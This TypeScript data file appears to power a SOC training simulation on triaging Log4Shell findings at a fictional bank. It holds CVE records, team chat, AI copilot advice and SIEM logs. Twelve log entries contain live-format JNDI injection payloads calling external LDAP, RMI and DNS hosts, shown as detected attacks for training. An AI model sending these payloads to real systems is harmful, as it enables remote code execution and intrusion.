    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-03 13:17',
    mitigationsDetected:
      'HTTP server disabled on management interface per network hardening baseline NB-2022-04. Mitigation verified by scan.',
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    description:
      "Privilege escalation in the Web UI feature of Cisco IOS XE allows an unauthenticated remote attacker to create an account with privilege level 15 access. A companion CVE (CVE-2023-20273) was used in conjunction to inject persistent implants. Exploitation requires the HTTP or HTTPS server feature to be enabled on the device.",
    affectedVersions: 'Cisco IOS XE all versions with HTTP Server feature enabled',
    remediationOptions: [
      'Disable HTTP Server: no ip http server / no ip http secure-server',
      'Apply Cisco IOS XE patches (October 2023)',
      'Restrict access to management interfaces by source IP ACL',
    ],
  },
  {
    id: 'noise-cve-2024-4577',
    cveId: 'CVE-2024-4577',
    name: 'PHP CGI Windows Argument Injection',
    assetId: 'legacy-php-intranet',
    scannerSeverity: 'Medium',
    scannerScore: 8.8,
    trueRisk: 'Medium',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-10 15:44',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    description:
      "An argument injection vulnerability in PHP running in CGI mode on Windows allows an unauthenticated attacker to execute arbitrary PHP code. Stems from a bypass of the CVE-2012-1823 patch in specific locale configurations. Affects the legacy PHP intranet app — the only Windows-based PHP CGI deployment at Meridian.",
    affectedVersions: 'PHP 8.3 < 8.3.8, PHP 8.2 < 8.2.20, PHP 8.1 < 8.1.29',
    remediationOptions: [
      'Upgrade PHP to 8.3.8, 8.2.20, or 8.1.29',
      'Switch from CGI to FPM or FastCGI mode',
      'Apply URL rewrite rules to block exploit patterns',
    ],
  },
  {
    id: 'noise-cve-2023-44487',
    cveId: 'CVE-2023-44487',
    name: 'HTTP/2 Rapid Reset Denial of Service',
    assetId: 'api-gateway-prod',
    scannerSeverity: 'Medium',
    scannerScore: 7.5,
    trueRisk: 'Medium',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-09 08:31',
    mitigationsDetected:
      'RST_STREAM rate limiting applied at load balancer layer (implemented 2023-11-01). Partial mitigation.',
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H',
    description:
      'The HTTP/2 Rapid Reset attack exploits the HTTP/2 protocol by sending a stream of HEADERS frames followed immediately by RST_STREAM frames, causing the server to expend CPU resources on stream cancellation. Exploited at record scale (398M rps) against major internet infrastructure in September 2023.',
    affectedVersions: 'All HTTP/2 server implementations — requires vendor-specific patches',
    remediationOptions: [
      'Apply vendor HTTP/2 patch (Nginx 1.25.3, Apache 2.4.58, or equivalent)',
      'Implement RST_STREAM rate limiting at the load balancer',
      'Set HTTP/2 stream limits per connection',
    ],
  },
  {
    id: 'noise-cve-2024-23897',
    cveId: 'CVE-2024-23897',
    name: 'Jenkins CLI Arbitrary File Read',
    assetId: 'jenkins-ci-prod',
    scannerSeverity: 'Medium',
    scannerScore: 9.8,
    trueRisk: 'Medium',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-08 14:22',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L',
    description:
      "Jenkins's built-in CLI uses the args4j library, which replaces an @ character followed by a file path with the file's contents. An unauthenticated attacker can exploit this to read arbitrary files from the Jenkins controller filesystem, including credentials.xml, secrets, and private keys. Used in ransomware pre-positioning campaigns.",
    affectedVersions: 'Jenkins < 2.442, Jenkins LTS < 2.426.3',
    remediationOptions: [
      'Upgrade Jenkins to 2.442 or Jenkins LTS 2.426.3',
      'Disable CLI access if not required (Manage Jenkins → Security → CLI)',
      'Rotate all secrets stored in Jenkins credentials store after patching',
    ],
  },
]

export const FINDINGS: Finding[] = [...LOG4J_FINDINGS, ...NOISE_FINDINGS]

export function getFinding(id: string): Finding | undefined {
  return FINDINGS.find((f) => f.id === id)
}

// ─── CHAT DATA ─────────────────────────────────────────────────────────────

export const SOC_ALERTS_CHANNEL: ChatMessage[] = [
  {
    id: 'vulnbot-1',
    sender: 'VulnBot',
    senderRole: 'Automated Scanner',
    timestamp: 'Today 06:14',
    isBot: true,
    content: `🚨 CRITICAL FINDING BATCH — IMMEDIATE ATTENTION REQUIRED

Scan ID: SC-20260412-0614  ·  CVE: CVE-2021-44228 (Log4Shell)  ·  CVSS: 10.0 CRITICAL
Assets Affected: 7  ·  All scanner-rated CRITICAL

Affected assets:
  • core-banking-txn-svc
  • customer-portal-web
  • internal-wiki-confluence
  • marketing-microsite
  • legacy-reporting-server
  • payroll-system
  • dev-test-sandbox-01

⚠️ SIEM correlation: 12 active exploitation attempts detected against core-banking-txn-svc in the past 6 hours (23:48–06:14 UTC).

Ticket created: SEC-5012  ·  Priority: P1  ·  Assigned: Junior Analyst
SLA: 4 hours  ·  Due: 10:14 AM`,
  },
  {
    id: 'vulnbot-2',
    sender: 'VulnBot',
    senderRole: 'Automated Scanner',
    timestamp: 'Today 06:14',
    isBot: true,
    content:
      'Threat intelligence matched: CVE-2021-44228 exploit signatures detected in SIEM log stream SIEM-7823. Source IPs flagged in ThreatConnect feed (confidence: High). Recommend analyst review and contextual triage before escalation to CISO.',
  },
]

export const PRIYA_DM: ChatMessage[] = [
  {
    id: 'priya-1',
    sender: 'Priya Menon',
    senderRole: 'Senior Security Analyst',
    timestamp: 'Today 07:22',
    content: `Hey — looks like VulnBot fired off a big one overnight. I've glanced at the SEC-5012 ticket. Seven Log4Shell findings, all scanner-rated Critical 10.

I need you to take point on this. Don't just take the scanner scores at face value — think carefully about each asset and what the actual risk is given what you know about the environment.

A few things to keep in mind as you work through it:
• The scanner scores by version, not by config. That matters here.
• Check the asset CMDB before you assign a rating. Network exposure and business function both affect blast radius.
• The SIEM data is worth a look for the core banking finding specifically.

I'm here if you need to think through anything. Use the AI Copilot for reasoning — it's good for talking things through — but the final call is always yours.

File your risk register entries when you're done. I'll review and co-sign before we send to the CISO.

Good luck 💪`,
  },
  {
    id: 'priya-2',
    sender: 'Priya Menon',
    senderRole: 'Senior Security Analyst',
    timestamp: 'Today 08:05',
    content: `Also — I know it's tempting to flag everything Critical and move on. That's the wrong call here, and it creates extra work for the remediation team.

A thoughtful analyst who overrides a scanner rating with a well-reasoned justification is more valuable than one who just forwards the alert. Make the call.`,
  },
]

// ─── COPILOT MESSAGES ──────────────────────────────────────────────────────

export const COPILOT_MESSAGES: CopilotMessage[] = [
  {
    id: 'cop-1',
    role: 'user',
    content:
      'What does JNDI lookup mean in the context of Log4j and why does disabling it matter?',
  },
  {
    id: 'cop-2',
    role: 'assistant',
    content: `Good question — JNDI stands for Java Naming and Directory Interface. It's a Java API that allows applications to look up resources (database connections, config objects) by name from an external directory service like LDAP, RMI, or DNS.

Log4Shell abuses this: Log4j 2.x had a feature where if you logged a string containing \`\${jndi:ldap://...}\`, it would reach out over the network to that LDAP server, retrieve a remote Java class, and execute it. It was designed as a convenience feature but effectively turned any log message containing user-controlled input into a remote code execution vector.

Disabling JNDI lookups via the JVM flag \`-Dlog4j2.formatMsgNoLookups=true\` tells Log4j to stop treating \`\${...}\` expressions in log strings as executable lookups — instead it logs them as literal text. This breaks the exploit chain at step 3 even if an attacker sends a malicious string.

Important: this is a mitigation, not a fix. The vulnerable version is still present. If the flag is ever removed, the risk returns. Full remediation requires upgrading Log4j to 2.17.1+.

What are you looking at right now?`,
  },
  {
    id: 'cop-3',
    role: 'user',
    content:
      'The marketing-microsite asset. Scanner says Critical 10 but the mitigations field says JNDI is disabled. Should I downgrade this?',
  },
  {
    id: 'cop-4',
    role: 'assistant',
    content: `I can help you think through this, but the call is yours — that's the point of the triage process.

A few things worth sitting with before you assign a rating:

**Is the mitigation actually in place?** "Mitigations detected" means the scanner found evidence of the config flag — but scanners can be wrong, and configs can be misapplied. Have you looked at the change history for this asset? When was the flag deployed, who approved it, and is there a change ticket you can reference? That's the difference between "mitigation detected" and "mitigation verified."

**Does the business function change your calculus?** A Critical finding on a system holding no customer data and having no path into financial systems has a very different blast radius than the same finding on the core banking service. Have you read the asset's CMDB entry?

**Think through the exploit chain.** Log4Shell requires: (1) attacker sends malicious string → (2) application logs it through Log4j → (3) Log4j makes an outbound JNDI callback to attacker infrastructure → (4) attacker returns a malicious Java class → (5) JVM executes it. If \`formatMsgNoLookups\` is genuinely active, step 3 doesn't happen. Does the attack complete without step 3?

I'm not going to tell you what score to assign — reasoning through this is the work. But I'd suggest verifying the mitigation record before you commit to a rating.

What does the change history show?`,
  },
]

// ─── SKILL MAP ─────────────────────────────────────────────────────────────

export const SKILL_MAP: SkillEntry[] = [
  { name: 'Vulnerability Analysis', before: 62, after: 78, max: 100 },
  { name: 'Risk Reasoning', before: 44, after: 71, max: 100 },
  { name: 'Business Context', before: 38, after: 65, max: 100 },
  { name: 'AI Collaboration', before: 55, after: 67, max: 100 },
]

// ─── TOOL TILES ────────────────────────────────────────────────────────────

// ─── SIEM LOGS ─────────────────────────────────────────────────────────────
// 25 events for core-banking-txn-svc, chronological order.
// 12 exploit attempts (ruleMatched: 'LOG4J-JNDI-001') consistent with
// finding-core-banking threatIntel. 13 background events (normal traffic).

export const SIEM_LOGS: SiemEvent[] = [
  // ── Background: previous-evening traffic ──────────────────────────────────
  {
    id: 'siem-bg-01',
    timestamp: '2026-04-11 19:33:07',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-bg-02',
    timestamp: '2026-04-11 20:15:23',
    sourceIp: '203.0.113.12',
    method: 'POST',
    uri: '/api/v2/transfer',
    payload: 'Authenticated transfer — session token valid, content-type: application/json',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-bg-03',
    timestamp: '2026-04-11 21:02:44',
    sourceIp: '10.0.1.20',
    sourceLabel: 'data-warehouse-svc',
    method: 'GET',
    uri: '/api/v1/ledger/batch',
    payload: 'Internal service call — batch ledger reconciliation (nightly)',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-bg-04',
    timestamp: '2026-04-11 22:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-bg-05',
    timestamp: '2026-04-11 22:44:19',
    sourceIp: '10.0.2.5',
    sourceLabel: 'corp-auth-svc',
    method: 'POST',
    uri: '/api/v1/auth/token',
    payload: 'Service-to-service token refresh — principal: svc-reporting@meridian.internal',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-bg-06',
    timestamp: '2026-04-11 23:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },

  // ── EXPLOIT WINDOW: 23:48 – 06:14 ──────────────────────────────────────
  {
    id: 'siem-exploit-01',
    timestamp: '2026-04-11 23:48:12',
    sourceIp: '45.142.212.100',
    sourceLabel: 'TOR exit node',
    method: 'POST',
    uri: '/api/v2/transfer',
    payload: 'X-Api-Version: ${jndi:ldap://45.142.212.100:1389/exploit}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-exploit-02',
    timestamp: '2026-04-11 23:51:33',
    sourceIp: '45.142.212.100',
    sourceLabel: 'TOR exit node',
    method: 'GET',
    uri: '/api/v1/accounts',
    payload: 'User-Agent: Mozilla/5.0 ${jndi:ldap://45.142.212.100/ua}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-exploit-03',
    timestamp: '2026-04-11 23:57:08',
    sourceIp: '185.220.101.45',
    sourceLabel: 'known scanner infra',
    method: 'GET',
    uri: '/api/v2/accounts/search',
    payload: 'User-Agent: ${jndi:ldap://185.220.101.45/a}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-exploit-04',
    timestamp: '2026-04-12 00:03:44',
    sourceIp: '194.165.16.29',
    sourceLabel: 'prior C2 indicator',
    method: 'POST',
    uri: '/api/v1/auth/login',
    payload: 'body.username: ${jndi:ldap://194.165.16.29/x}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-exploit-05',
    timestamp: '2026-04-12 00:17:22',
    sourceIp: '91.92.251.103',
    sourceLabel: 'repeat offender',
    method: 'GET',
    uri: '/api/v1/transactions',
    payload: 'X-Api-Version: ${jndi:rmi://91.92.251.103/j}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-exploit-06',
    timestamp: '2026-04-12 00:38:55',
    sourceIp: '91.92.251.103',
    sourceLabel: 'repeat offender',
    method: 'POST',
    uri: '/api/v2/transfer',
    payload: 'X-Forwarded-For: ${jndi:ldap://91.92.251.103/f}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-07',
    timestamp: '2026-04-12 01:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-exploit-07',
    timestamp: '2026-04-12 01:14:19',
    sourceIp: '45.142.212.100',
    sourceLabel: 'TOR exit node',
    method: 'GET',
    uri: '/api/v1/accounts',
    payload: 'X-Api-Version: ${jndi:dns://45.142.212.100/b}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-08',
    timestamp: '2026-04-12 02:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-exploit-08',
    timestamp: '2026-04-12 02:33:07',
    sourceIp: '185.220.101.45',
    sourceLabel: 'known scanner infra',
    method: 'POST',
    uri: '/api/v1/auth/login',
    payload: 'User-Agent: ${jndi:rmi://185.220.101.45/j}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-09',
    timestamp: '2026-04-12 03:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-exploit-09',
    timestamp: '2026-04-12 03:17:41',
    sourceIp: '194.165.16.29',
    sourceLabel: 'prior C2 indicator',
    method: 'GET',
    uri: '/api/v2/compliance/report',
    payload: 'X-Api-Version: ${jndi:dns://194.165.16.29/a}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-10',
    timestamp: '2026-04-12 04:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-exploit-10',
    timestamp: '2026-04-12 04:52:28',
    sourceIp: '45.142.212.100',
    sourceLabel: 'TOR exit node',
    method: 'POST',
    uri: '/api/v1/payments/wire',
    payload: 'User-Agent: Mozilla/5.0 ${jndi:ldap://45.142.212.100/ua}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-11',
    timestamp: '2026-04-12 05:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-exploit-11',
    timestamp: '2026-04-12 05:44:16',
    sourceIp: '91.92.251.103',
    sourceLabel: 'repeat offender',
    method: 'GET',
    uri: '/api/v1/accounts',
    payload: 'X-Api-Version: ${jndi:ldap://91.92.251.103:1389/exploit}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-12',
    timestamp: '2026-04-12 06:00:01',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
  {
    id: 'siem-exploit-12',
    timestamp: '2026-04-12 06:09:03',
    sourceIp: '91.92.251.103',
    sourceLabel: 'repeat offender',
    method: 'POST',
    uri: '/api/v2/transfer',
    payload: 'X-Api-Version: ${jndi:ldap://91.92.251.103:1389/exploit}',
    severity: 'critical',
    ruleMatched: 'LOG4J-JNDI-001',
    action: 'ALERT',
  },
  {
    id: 'siem-bg-13',
    timestamp: '2026-04-12 06:15:44',
    sourceIp: '10.0.1.50',
    sourceLabel: 'internal-monitor',
    method: 'GET',
    uri: '/actuator/health',
    payload: 'HTTP 200 OK — scheduled health probe',
    severity: 'info',
    ruleMatched: null,
    action: 'PASS',
  },
]

// ─── TOOL TILES ────────────────────────────────────────────────────────────
export const TOOL_TILES = [
  {
    id: 'tickets',
    name: 'Tickets',
    description: 'SEC-5012 — Triage Log4Shell findings',
    icon: 'Ticket' as const,
    badge: { count: 1, label: 'Open', color: 'blue' as const },
    status: 'active' as const,
  },
  {
    id: 'vuln-dashboard',
    name: 'Vulnerability Dashboard',
    description: 'Qualys scan results, finding details, and CVE data',
    icon: 'Shield' as const,
    badge: { count: 7, label: 'Critical', color: 'red' as const },
    status: 'active' as const,
  },
  {
    id: 'cmdb',
    name: 'Asset Inventory (CMDB)',
    description: 'Asset register, network topology, data classification',
    icon: 'Database' as const,
    badge: null,
    status: 'active' as const,
  },
  {
    id: 'siem',
    name: 'SIEM / Log Search',
    description: 'Splunk-style log search and threat correlation',
    icon: 'Terminal' as const,
    badge: { count: 12, label: 'Alerts', color: 'orange' as const },
    status: 'active' as const,
  },
  {
    id: 'identity',
    name: 'Identity Console',
    description: 'IAM, privileged access, and service accounts',
    icon: 'Key' as const,
    badge: { count: 5, label: 'Stale', color: 'orange' as const },
    status: 'active' as const,
  },
]
